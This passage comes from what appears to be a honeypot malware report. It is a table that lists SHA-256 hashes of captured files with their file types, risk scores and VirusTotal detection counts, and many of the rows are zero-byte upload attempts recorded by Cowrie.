| `cb199f6560445b0ce5d20c34e06c5d04a4f56838c693b7c8d27476ee8855e35b` | Unknown binary | `cb199f6560445b0c...` | 0/100 | 🟢 LOW | 0/74 ✅ |
| `cb1c3496202d7eb1803dc24fbecc332a245b52878084c1af23c2cca3ea52de09` | ELF Binary (Linux executable) (ARM 32-bit) | `cb1c3496202d7eb1...` | 85/100 | 🔴 HIGH | **39/75** 🔴 |
| `cc653189103bd14e46958bae5f37f94852b7d54ced5662bf7858801c138645a8` | ELF Binary (Linux executable) (MIPS 32-bit) | `cc653189103bd14e...` | 64/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `cc87390d87be2b8377ffe32df42d30c56b46c0293ae7a126f466140ad2c2577f` | ELF Binary (Linux executable) (ARM 32-bit) | `cc87390d87be2b83...` | 84/100 | 🔴 HIGH | **36/75** 🔴 |
| `ccb54c893ebd9a3818b1278f1a8863b6efbb7d637a7774a4a1f45d9c798ff4f7` | ELF Binary (Linux executable) (x86-64 64-bit) | `ccb54c893ebd9a38...` | 31/100 | 🟢 LOW | **3/75** 🔴 |
| `ccdb70fd06c1c87dfcdfb05f5579bd6df127662a3e8a9cf0ceb2658701618c8b` | Bash Script | `ccdb70fd06c1c87d...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `cd6dc7a2725ad8550e21cc16f471519e3e2abd32df2acb45804d5af6a078c44f` | ELF Binary (Linux executable) (RISC-V 64-bit) | `cd6dc7a2725ad855...` | 44/100 | 🟡 MEDIUM | **35/74** 🔴 |
| `cd9655a77201f73e69953ec5b53f898de41983c1b4dcedd0c431955b9c20b241` | ELF Binary (Linux executable) (ARM 32-bit) | `cd9655a77201f73e...` | 86/100 | 🔴 HIGH | **41/74** 🔴 |
| `ce3cb467257e402122e4ab5f3f40fefcbdb4a662664659672a38967ee8aaaad0` | ELF Binary (Linux executable) (x86-64 64-bit) | `ce3cb467257e4021...` | 45/100 | 🟡 MEDIUM | **38/74** 🔴 |
| `cef2362df38c68f27aaff24271ed5fcc444795971d1b06fbfbc183a61cf6e1a1` | ELF Binary (Linux executable) (ARM 32-bit) | `cef2362df38c68f2...` | 53/100 | 🟡 MEDIUM | **32/73** 🔴 |
| `cef714f762fe668a28a3df64c4651571638939aebdb5939e8ccf23d8fbd3b008` | ELF Binary (Linux executable) (x86-64 64-bit) | `cef714f762fe668a...` | 37/100 | 🟢 LOW | **19/75** 🔴 |
| `cf0b50b8b7a861c3490889683d857e50b54d0e4975678d58778bba800b589db8` | Shell Script | `cf0b50b8b7a861c3...` | 59/100 | 🟡 MEDIUM | **24/75** 🔴 |
| `cf8d2f6b2c8972d6418e690c06d538e1d81a28fc16ecf998897ea9a4976d61b3` | Shell Script | `cf8d2f6b2c8972d6...` | 52/100 | 🟡 MEDIUM | **6/74** 🔴 |
| `cfd7ad5fd929fbdef0af698ee1f7f1624ed46109a50125f7ab39b14bd84dfcac` | ELF Binary (Linux executable) (x86-64 64-bit) | `cfd7ad5fd929fbde...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `d02f97bf8d46da0f09d12d4703053fca5b8f703f9a63b1b0a850f005c0f001c3` | ELF Binary (Linux executable) (MIPS 32-bit) | `d02f97bf8d46da0f...` | 44/100 | 🟡 MEDIUM | **36/74** 🔴 |
| `d06f4d5357a82aa87794436260e6059397ac3d5e42d916ea8d898d34a9944bab` | Unknown binary | `d06f4d5357a82aa8...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `d0f5cafd9fb6a363a8b97c84a3546f601a4ba10d49cdd7dae418288caec6940b` | ELF Binary (Linux executable) (x86 32-bit) | `d0f5cafd9fb6a363...` | 53/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `d1272c36897a7a76a35c07e47815c05a86b15138854438c104790e94d3e286b6` | ELF Binary (Linux executable) (x86 32-bit) | `d1272c36897a7a76...` | 41/100 | 🟡 MEDIUM | **29/75** 🔴 |
| `d16bffbd3ba31504aea1fc01e66e29ad5927830ea5e2cc49369e82a7c68ec5c0` | ELF Binary (Linux executable) (x86-64 64-bit) | `d16bffbd3ba31504...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `d1cac82f44b54b0fd244a9e4122811e9ae108a197c7a65a20fd2e7552683e68e` | ELF Binary (Linux executable) (AArch64 64-bit) | `d1cac82f44b54b0f...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `d44edce44672d1c036650973eb16ae1398e7ae936c3000e8a1342e49d97cec6d` | ELF Binary (Linux executable) (ARM 32-bit) | `d44edce44672d1c0...` | 64/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `d45935ba4fc0213cff236e68a531c80aef0e40c5149866ec8435130e512b5e65` | ELF Binary (Linux executable) (x86-64 64-bit) | `d45935ba4fc0213c...` | 44/100 | 🟡 MEDIUM | **36/74** 🔴 |
| `d46555af1173d22f07c37ef9c1e0e74fd68db022f2b6fb3ab5388d2c5bc6a98e` | Bash Script | `d46555af1173d22f...` | 71/100 | 🔴 HIGH | **28/75** 🔴 |
| `d4d4494dc86c3787abbd8a671ac4b449faba9a38b44a486335d974c0d059ca9d` | Bash Script | `d4d4494dc86c3787...` | 46/100 | 🟡 MEDIUM | **15/73** 🔴 |
| `d58ed4e7cf9ab3181cb59e18050cd9d4c41b334f0f07be08abe5bafed5c04069` | ELF Binary (Linux executable) (ARM 32-bit) | `d58ed4e7cf9ab318...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `d59a4194ec66b508697d67d71b69f74f590e8a8bb346507075b3ded56854a374` | ELF Binary (Linux executable) (ARM 32-bit) | `d59a4194ec66b508...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `d6f225d1c58a1ea7b4ee54afe26607b8f5d93c5ee3092e5ea4271ac7cc606890` | ELF Binary (Linux executable) (ARM 32-bit) | `d6f225d1c58a1ea7...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `d70f917e35813a7ae323e6b2b539d6dbbfc3a3a6599f1fed93430b14ca08b141` | ELF Binary (Linux executable) (ARM 32-bit) | `d70f917e35813a7a...` | 45/100 | 🟡 MEDIUM | **38/75** 🔴 |
| `d7f98e379c400c13340781ccb65017c000330824ea26680866b9d3e43d641721` | ELF Binary (Linux executable) (x86-64 64-bit) | `d7f98e379c400c13...` | 45/100 | 🟡 MEDIUM | **37/74** 🔴 |
| `d83cc3dfc7e0bad6f886c68810deadd43ab37f241c691787b3129ce6faada2bf` | Unknown binary | `d83cc3dfc7e0bad6...` | 0/100 | 🟢 LOW | Not in VT |
| `d844abcf0aeac0ca9bf79e8a504ea97f22d9c2e4c010e2da6a46a4c2743c5bb9` | ELF Binary (Linux executable) (ARM 32-bit) | `d844abcf0aeac0ca...` | 63/100 | 🟡 MEDIUM | **32/73** 🔴 |
| `d84ff228ed45e928bb596f87e9ca16f56d314ed26ba08d97e715c87a51661365` | Unknown binary | `d84ff228ed45e928...` | 0/100 | 🟢 LOW | Not in VT |
| `d8947327da3824306236e1d2a54316465f17147fa66ca7d113af1c3a62a1b709` | Bash Script | `d8947327da382430...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `daeb4dddaefa21f1e952b3a3e606f91d7c95955db3458730d30a0a218d005246` | ELF Binary (Linux executable) (ARM 32-bit) | `daeb4dddaefa21f1...` | 85/100 | 🔴 HIGH | **38/75** 🔴 |
| `daf823f9178b952c906e87afa36481de8978fcdeb3caf58bd1f0b397b1b706d2` | Shell Script | `daf823f9178b952c...` | 67/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `db2b1183a337cdf116ec3158067f70502e4534b6c27dd3a984c0bacb030732d5` | ELF Binary (Linux executable) (x86-64 64-bit) | `db2b1183a337cdf1...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `dbb7ebb960dc0d5a480f97ddde3a227a2d83fcaca7d37ae672e6a0a6785631e9` | ELF Binary (Linux executable) (AArch64 64-bit) | `dbb7ebb960dc0d5a...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `dbf5373811d5d3efdadfee71741e311c06c7677cf4953deb0bf98e20af604bed` | ELF Binary (Linux executable) (x86 32-bit) | `dbf5373811d5d3ef...` | 40/100 | 🟡 MEDIUM | **26/75** 🔴 |
| `dc1d50597225317d5a9f93841f59c6f03ace0fbe217a23246c2e8be4841e49b8` | Shell Script | `dc1d50597225317d...` | 74/100 | 🔴 HIGH | **10/74** 🔴 |
| `dc8a54933fa0427b2dfa4988fb42251ffaa4be83d27c769d4ea9f64b7a473d64` | ELF Binary (Linux executable) (x86-64 64-bit) | `dc8a54933fa0427b...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `dcac02c71bd67e7ce708e2fad709059b817ebdde9796542ef16855de5c7b9a41` | ELF Binary (Linux executable) (ARM 32-bit) | `dcac02c71bd67e7c...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `de37b9396eabaa51f9d6b5fd65622336d18f8ece75d068f371e685e057803dcf` | Unknown binary | `de37b9396eabaa51...` | 40/100 | 🟡 MEDIUM | Not in VT |
| `de50ba349cff742b2515b561569f7ede1d7c37c0bccfc20e9c0cc58df2bc6401` | Unknown binary | `de50ba349cff742b...` | 0/100 | 🟢 LOW | Not in VT |
| `dedf88d0d429ac2540973b826624f09397a1bf905aa48800188c0b0b8390df2d` | Shell Script | `dedf88d0d429ac25...` | 60/100 | 🟡 MEDIUM | Not in VT |
| `df646ec1e142dbb41c6145d02aeda3322bd0b6addb1c338fa3a0116be7c9434f` | ELF Binary (Linux executable) (ARM 32-bit) | `df646ec1e142dbb4...` | 60/100 | 🟡 MEDIUM | **26/74** 🔴 |
| `df78602fd918d9e393d5d8aaf01fa76e01b615578cdbf513589319932fe3099b` | Shell Script | `df78602fd918d9e3...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `dfff309c7c3eb4d037cfab4db378e3ab91cba2cf30e74c1db0715a336c906b7b` | ELF Binary (Linux executable) (x86-64 64-bit) | `dfff309c7c3eb4d0...` | 31/100 | 🟢 LOW | **4/74** 🔴 |
| `e08d30163fa26b3785d00b9a95456cda74db2e95935e6288a0ce8e53ffbae5f5` | Unknown binary | `e08d30163fa26b37...` | 0/100 | 🟢 LOW | Not in VT |
| `e096bf51ba4bb7e4791166f7a35befb5a74b9ed2794f80ef7b913c6f16f7bd41` | Bash Script | `e096bf51ba4bb7e4...` | 74/100 | 🔴 HIGH | **35/75** 🔴 |
| `e0e21cf140a749c8b5a192067c7d57bec0ca935c5cfbd600bc4e8f6dbb2416a9` | ELF Binary (Linux executable) (MIPS 32-bit) | `e0e21cf140a749c8...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `e150a1ec81e8e93e1eae2c3a77e66ec6dbd6a3b460f89c1d08aecf422ee401a0` | Unknown binary | `e150a1ec81e8e93e...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `e1a7aead734c79d37f42cbc8fac0f9fddfe6154ad8a892bb679fd9eb0fa49ee7` | ELF Binary (Linux executable) (x86-64 64-bit) | `e1a7aead734c79d3...` | 45/100 | 🟡 MEDIUM | **38/75** 🔴 |
| `e20f675c8df2bf4abbe8868e0cf7e16869473c9d4fe22e8b8e52d458e9880ac6` | ELF Binary (Linux executable) (x86-64 64-bit) | `e20f675c8df2bf4a...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `e27e963b2b49cc758ddd65456d335d0183ca9ddc54349494d6a9f49d7c0603f4` | ELF Binary (Linux executable) (ARM 32-bit) | `e27e963b2b49cc75...` | 87/100 | 🔴 HIGH | **42/74** 🔴 |
| `e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `e3fcfcf7146caed0b23e2a2e2ecaa4d0b4ed898c74bc8ac6d5bf95bd28c65589` | ELF Binary (Linux executable) (x86-64 64-bit) | `e3fcfcf7146caed0...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `e479462010c2514b9fa8513bbd3d515fe665d58d6514f7e78411131ff3090ed9` | Shell Script | `e479462010c2514b...` | 80/100 | 🔴 HIGH | **25/75** 🔴 |
| `e48278fbe3d856e7c8e337eb92c75044bd2c36edb467a40b19d4830d0fd47357` | Shell Script | `e48278fbe3d856e7...` | 72/100 | 🔴 HIGH | **5/75** 🔴 |
| `e51c0db804508c31cb85c858eebb684d14d5386ca7ad733b97d460ef763546e7` | ELF Binary (Linux executable) (MIPS 32-bit) | `e51c0db804508c31...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `e53619ba943f2780f1ec5022fecd0bf50c38789c5c56ab39b256b7331d014e03` | Unknown binary | `e53619ba943f2780...` | 52/100 | 🟡 MEDIUM | **32/74** 🔴 |
| `e59869b224e3485f299c1ce89d76b16c0d0f918e1b631777f91258a1c0a3a8af` | ELF Binary (Linux executable) (MIPS 32-bit) | `e59869b224e3485f...` | 86/100 | 🔴 HIGH | **39/73** 🔴 |
| `e5e997de5ae54daa05dd08d59e7ea85ef384ed2b13836d87f99cd8b2cc69f3b2` | ELF Binary (Linux executable) (ARM 32-bit) | `e5e997de5ae54daa...` | 30/100 | 🟢 LOW | Not in VT |
| `e60956d9926d18dad03ca3fdf71dfe8e1ac47300c8fe12a4248354c60fbfba66` | ELF Binary (Linux executable) (ARM 32-bit) | `e60956d9926d18da...` | 83/100 | 🔴 HIGH | **33/75** 🔴 |
| `e72bf443679c7600a770dcc08f9de1ac5a1325c9fe3c938485ad8634d9d21606` | ELF Binary (Linux executable) (x86 32-bit) | `e72bf443679c7600...` | 43/100 | 🟡 MEDIUM | **34/74** 🔴 |
| `e7ffadca7485550fa00a049f12f3e7e957f7fc19dae3229927af7cc39b13ba46` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `e7ffadca7485550f...` | 87/100 | 🔴 HIGH | **44/75** 🔴 |
| `e822f5ecc9c6ca5e8bce8a3d97cfbddd65fe4ed05488e27f9390903163364524` | Shell Script | `e822f5ecc9c6ca5e...` | 61/100 | 🟡 MEDIUM | **28/73** 🔴 |
| `e8c0c3b714243b977d7279d191686a355c2ef73bcda1dbbca1c4f751f33c2286` | ELF Binary (Linux executable) (x86 32-bit) | `e8c0c3b714243b97...` | 46/100 | 🟡 MEDIUM | **40/74** 🔴 |
| `e93228129efcb6cb49794ab64e4ea6828b466f781ca1459b58ebfe3cd91a415e` | ELF Binary (Linux executable) (x86-64 64-bit) | `e93228129efcb6cb...` | 45/100 | 🟡 MEDIUM | **40/76** 🔴 |
| `e948036f1c3b3024a6864fa1c49332c80e1fd28484cf487233a50154ffe104f8` | ELF Binary (Linux executable) (x86-64 64-bit) | `e948036f1c3b3024...` | 44/100 | 🟡 MEDIUM | **36/74** 🔴 |
| `e981d296a7034bc03a3a84185b5ac07d26afc01004f55cafadfaad1c42d70f40` | ELF Binary (Linux executable) (RISC-V 64-bit) | `e981d296a7034bc0...` | 42/100 | 🟡 MEDIUM | **32/74** 🔴 |
| `e9e811df09f41652472bd50b45cb35fe890bb04746be051ce1d4443f4c7f69f4` | Unknown binary | `e9e811df09f41652...` | 0/100 | 🟢 LOW | Not in VT |
| `ea216a198d94c3c5543dc0a1bb6b09704be0491b052779e0fc19a6e372cfcae4` | ELF Binary (Linux executable) (ARM 32-bit) | `ea216a198d94c3c5...` | 30/100 | 🟢 LOW | Not in VT |
| `ea73a088909b53110444807188562c406c6c6c89b3748aee016bc996ab1f1318` | Unknown binary | `ea73a088909b5311...` | 55/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `eaf9adb4bb80316a3aafceabc0f2ed2aed7c76cf134b9b7c66226fc4f003aa97` | ELF Binary (Linux executable) (x86-64 64-bit) | `eaf9adb4bb80316a...` | 45/100 | 🟡 MEDIUM | **38/74** 🔴 |
| `eb57ca3dbad519573d65317a8b35ddfb6921e6cf6d44aafd466f856283e28803` | ELF Binary (Linux executable) (x86-64 64-bit) | `eb57ca3dbad51957...` | 45/100 | 🟡 MEDIUM | **38/75** 🔴 |
| `eb833c08985e773b44477dcea23305a8092bd59d4590734c9b3ebb008d7e59ce` | ELF Binary (Linux executable) (ARM 32-bit) | `eb833c08985e773b...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `ebe891df3802d21c34d1821c5c772d77de4c6e71eb84690ec19aecb923a95aca` | ELF Binary (Linux executable) (x86-64 64-bit) | `ebe891df3802d21c...` | 45/100 | 🟡 MEDIUM | **38/75** 🔴 |
| `ec690aedb4ff613d023585940f82a546cea7db498599fd0589fd77cbcb8a3d96` | Unknown binary | `ec690aedb4ff613d...` | 20/100 | 🟢 LOW | 0/75 ✅ |
| `ec69d3e0d4d9e797c2942cd2aa177b269db94edf5bd104d7a8eb2ecc73029b4c` | ELF Binary (Linux executable) (MIPS 32-bit) | `ec69d3e0d4d9e797...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `ed555255a37cf5daec7f617af1c5553723b47376830c666bdf036f5ea9e979e8` | Shell Script | `ed555255a37cf5da...` | 62/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `efe68f281085d381afbb5cf7292e4141c6e60481552a5a4b3d73dbd3a5f2b119` | Unknown binary | `efe68f281085d381...` | 0/100 | 🟢 LOW | Not in VT |
| `eff4cbad70d1a0cbf9c296ebb2ea16e25cf52cb961b278501081bd6a376f1652` | ELF Binary (Linux executable) (ARM 32-bit) | `eff4cbad70d1a0cb...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `f01cac66a63b3bfd7409e4bceef30973a813f6ed4e99958313657449b1c7490f` | ELF Binary (Linux executable) (x86-64 64-bit) | `f01cac66a63b3bfd...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `f02e6962e2c68d872cb05fccff53992cc90c52e8fe8a8ef9db5e610eea8d6b75` | ELF Binary (Linux executable) (MIPS 32-bit) | `f02e6962e2c68d87...` | 65/100 | 🟡 MEDIUM | **38/75** 🔴 |
| `f066d63e657d08a4df142b4815570c92963326da8a8f4e58c5964279ce6aa674` | ELF Binary (Linux executable) (x86-64 64-bit) | `f066d63e657d08a4...` | 46/100 | 🟡 MEDIUM | **41/75** 🔴 |
| `f0aa83bbbd2c75e2f71ec16029ee5fcfad59f3a8efa30a500b815f0f6c18d987` | ELF Binary (Linux executable) (x86-64 64-bit) | `f0aa83bbbd2c75e2...` | 43/100 | 🟡 MEDIUM | **34/74** 🔴 |
| `f11dd1e4a3d27eef85d44154d662ce94234ee71b54468aeb2c23edb30b74a5c5` | ELF Binary (Linux executable) (x86-64 64-bit) | `f11dd1e4a3d27eef...` | 45/100 | 🟡 MEDIUM | **37/74** 🔴 |
| `f18a1520de59c4f7bdacc41bfbecb29c0e5b01966c2ff7ca7f3ff114ec61a6d5` | Unknown binary | `f18a1520de59c4f7...` | 55/100 | 🟡 MEDIUM | **39/76** 🔴 |
| `f193db11dceb855f8b50a6dc966164199282a0a9eff24fa1d859913370205443` | ELF Binary (Linux executable) (x86-64 64-bit) | `f193db11dceb855f...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `f1bed76655cc8cce9ee9ac2857fed6b6cf1eb6a6d5446ae8144b6529d07ddf77` | Bash Script | `f1bed76655cc8cce...` | 74/100 | 🔴 HIGH | **36/75** 🔴 |
| `f200744b6900aeb0a27df08c71fc28a7f07b0aee21e844beca214eb8c4ab58dd` | ELF Binary (Linux executable) (x86-64 64-bit) | `f200744b6900aeb0...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `f29c23e3ce0a393d9cd5927b4873e8b9a4a8800e4a1270abfd8f279ae4041729` | Bash Script | `f29c23e3ce0a393d...` | 74/100 | 🔴 HIGH | **36/75** 🔴 |
| `f2ca1bb6c7e907d06dafe4687e579fce76b37e4e93b7605022da52e6ccc26fd2` | Unknown binary | `f2ca1bb6c7e907d0...` | 0/100 | 🟢 LOW | 0/74 ✅ |
| `f2d28067948df3ba5410da3fb2ef41fc25c16884291cf5c4ef316ed7fb72fa5c` | ELF Binary (Linux executable) (x86-64 64-bit) | `f2d28067948df3ba...` | 46/100 | 🟡 MEDIUM | **40/74** 🔴 |
| `f304c1bfc082214a49bc57db5cf41acb86b11a5a192a56d29a2cae5035753418` | ELF Binary (Linux executable) (ARM 32-bit) | `f304c1bfc082214a...` | 38/100 | 🟢 LOW | **21/75** 🔴 |
| `f3a8ffee82d63d285245f66f82f7add5a056a20f4b339e8cdd218ffd3ac6314d` | ELF Binary (Linux executable) (ARM 32-bit) | `f3a8ffee82d63d28...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `f609b7d911ffd85f90fa6cbb8575a9db5c5a235b58182e31a85a5c767910e1f1` | ELF Binary (Linux executable) (x86-64 64-bit) | `f609b7d911ffd85f...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `f66814ee042fa2e760fff4f9d07c8bb3dc11e51e37de78c183ed62c493a74145` | ELF Binary (Linux executable) (MIPS 32-bit) | `f66814ee042fa2e7...` | 37/100 | 🟢 LOW | **18/75** 🔴 |
| `f710e9b620d2748831b0499c764779633e95d67a2a310db72b4bf5b331505068` | Unknown binary | `f710e9b620d27488...` | 0/100 | 🟢 LOW | Not in VT |
| `f7134ec664ca003c740337cf7b2fbba1162430d86ca1d7a2b5c14fe0463d261b` | Unknown binary | `f7134ec664ca003c...` | 33/100 | 🟢 LOW | **33/75** 🔴 |
| `f746f461e20d92df054e1bdea69fe9b5b12324b0db96501f59fb4488057b8029` | ELF Binary (Linux executable) (x86-64 64-bit) | `f746f461e20d92df...` | 33/100 | 🟢 LOW | **8/73** 🔴 |
| `f7597a8801b1ed5ff0b097659faf1cc555aee03755f1d325c87cd93c6255cab7` | ELF Binary (Linux executable) (x86-64 64-bit) | `f7597a8801b1ed5f...` | 30/100 | 🟢 LOW | Not in VT |
| `f772dbf0e0b8bc9e935686d287f63b6577a7a08110350b745ff8e066cb753b8b` | Unknown binary | `f772dbf0e0b8bc9e...` | 23/100 | 🟢 LOW | **34/75** 🔴 |
| `f78d895a557bad77fd20f8185e6c0f274b69c94519f54b2877c6a5695b9b9ae4` | Bash Script | `f78d895a557bad77...` | 59/100 | 🟡 MEDIUM | **24/74** 🔴 |
| `f8a904aa0d94a489d010ce10b0cd5a3e2a581a543fbc1c3bd969442e5c1c3dda` | ELF Binary (Linux executable) (x86-64 64-bit) | `f8a904aa0d94a489...` | 39/100 | 🟢 LOW | **23/75** 🔴 |
| `f8b973a2386d9095f12e0e6192b77c1b7e2408a4c48f56b33f9e3ef362a9935b` | ELF Binary (Linux executable) (AArch64 64-bit) | `f8b973a2386d9095...` | 39/100 | 🟢 LOW | **24/75** 🔴 |
| `f90f4a51eb29f748e8ff0343496494edfc6f39fc89e758cc01f1d90bb0400aa5` | Bash Script | `f90f4a51eb29f748...` | 61/100 | 🟡 MEDIUM | **28/75** 🔴 |
| `f98dbadae30068adb731193506ff18a2d2aa22182902fae712e802eb3f1ec315` | Unknown binary | `f98dbadae30068ad...` | 0/100 | 🟢 LOW | 0/74 ✅ |
| `f9a1915d056acc36d5405d81c80d0065078b1e47d8003d41fcb823e9b2e27835` | ELF Binary (Linux executable) (x86 32-bit) | `f9a1915d056acc36...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `faa2d7bd3fdbbc72a47b9089b2e59cc2c6b60b33781debe1fcad34d54ea787a3` | ELF Binary (Linux executable) (x86-64 64-bit) | `faa2d7bd3fdbbc72...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `fab1754a61b7e16bb69883e2956615c2de9ec8b88fb265532ab71a5c8eedf4c4` | ELF Binary (Linux executable) (ARM 32-bit) | `fab1754a61b7e16b...` | 85/100 | 🔴 HIGH | **38/75** 🔴 |
| `fb16a7b6bac257b6f3e5bca7ccc0ebf083efc5aa8fd8e736521b81220a3f0e94` | ELF Binary (Linux executable) (x86-64 64-bit) | `fb16a7b6bac257b6...` | 40/100 | 🟡 MEDIUM | **26/75** 🔴 |
| `fba55fd42a6cb14c417c3922d09fbcd105bdce13aff48ef908e6a201174a535d` | ELF Binary (Linux executable) (x86-64 64-bit) | `fba55fd42a6cb14c...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `fbe93bd036a65ea3214e9f52f43f72769b701fcfc0bb4b9ce39bf39856c93908` | Unknown binary | `fbe93bd036a65ea3...` | 0/100 | 🟢 LOW | Not in VT |
| `fc63257f8f03c7bc6c780073a0e6995b6c9ea6aa4397f3efc757b1680ede3aff` | ELF Binary (Linux executable) (x86-64 64-bit) | `fc63257f8f03c7bc...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `fc92d793f39a56303ba508982745a0042600fafafbf7ff2933ea50f11ee076d5` | Unknown binary | `fc92d793f39a5630...` | 33/100 | 🟢 LOW | **8/75** 🔴 |
| `fca5efd09faee22a53491950ae840aba2988eb402d277f32335a39005b4defe7` | Unknown binary | `fca5efd09faee22a...` | 0/100 | 🟢 LOW | 0/74 ✅ |
| `fd759e637d53562c98e78158f0e2637d7393c61cfc4cd548489344e663220119` | ELF Binary (Linux executable) (x86-64 64-bit) | `fd759e637d53562c...` | 46/100 | 🟡 MEDIUM | **42/75** 🔴 |
| `fd777ba283a28723e0634c7679224680b8499d438c885a755ebda8011fbf466a` | Bash Script | `fd777ba283a28723...` | 76/100 | 🔴 HIGH | **40/75** 🔴 |
| `fda0c9e0c70fd497a50a6b22d331803f3bc350629e684cd808f72384c28c96b3` | Unknown binary | `fda0c9e0c70fd497...` | 0/100 | 🟢 LOW | Not in VT |
| `fe3574a50efc3cebc591804ef3b34791171b0c76e8154decd02e19abbfd716af` | ELF Binary (Linux executable) (ARM 32-bit) | `fe3574a50efc3ceb...` | 39/100 | 🟢 LOW | **23/75** 🔴 |
| `fe9cc07233143bc2c61cbd6e3f5c61ecb31a696252b78ac7406bca60efa5f827` | Unknown binary | `fe9cc07233143bc2...` | 0/100 | 🟢 LOW | 0/74 ✅ |
| `ff0505f010971ddaa354ff717283644d446b6ae27bd9f8ce2ff4a7ea575d3d18` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `ff0505f010971dda...` | 86/100 | 🔴 HIGH | **40/74** 🔴 |
| `tmp04fhcaag` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp09p0g9iz` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp0diql03z` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp0htt2zey` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp13ctnool` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp19kwh_v9` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp1ct1kkxh` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp1fcyk92w` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp1n234_9q` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp1r25_w58` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp1t7k5nx1` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp1t_oip1t` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp1xvx6zh8` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp24ulyw69` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp2j233i9c` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp2qxlb682` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp2ry1dhyb` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp2tj6p_2r` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp2vz7s8np` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
| `tmp351obsr1` | EMPTY — Zero-byte file. Upload attempt captured by Cowrie but no pay... | `e3b0c44298fc1c14...` | 0/100 | 🟢 LOW | Not in VT |
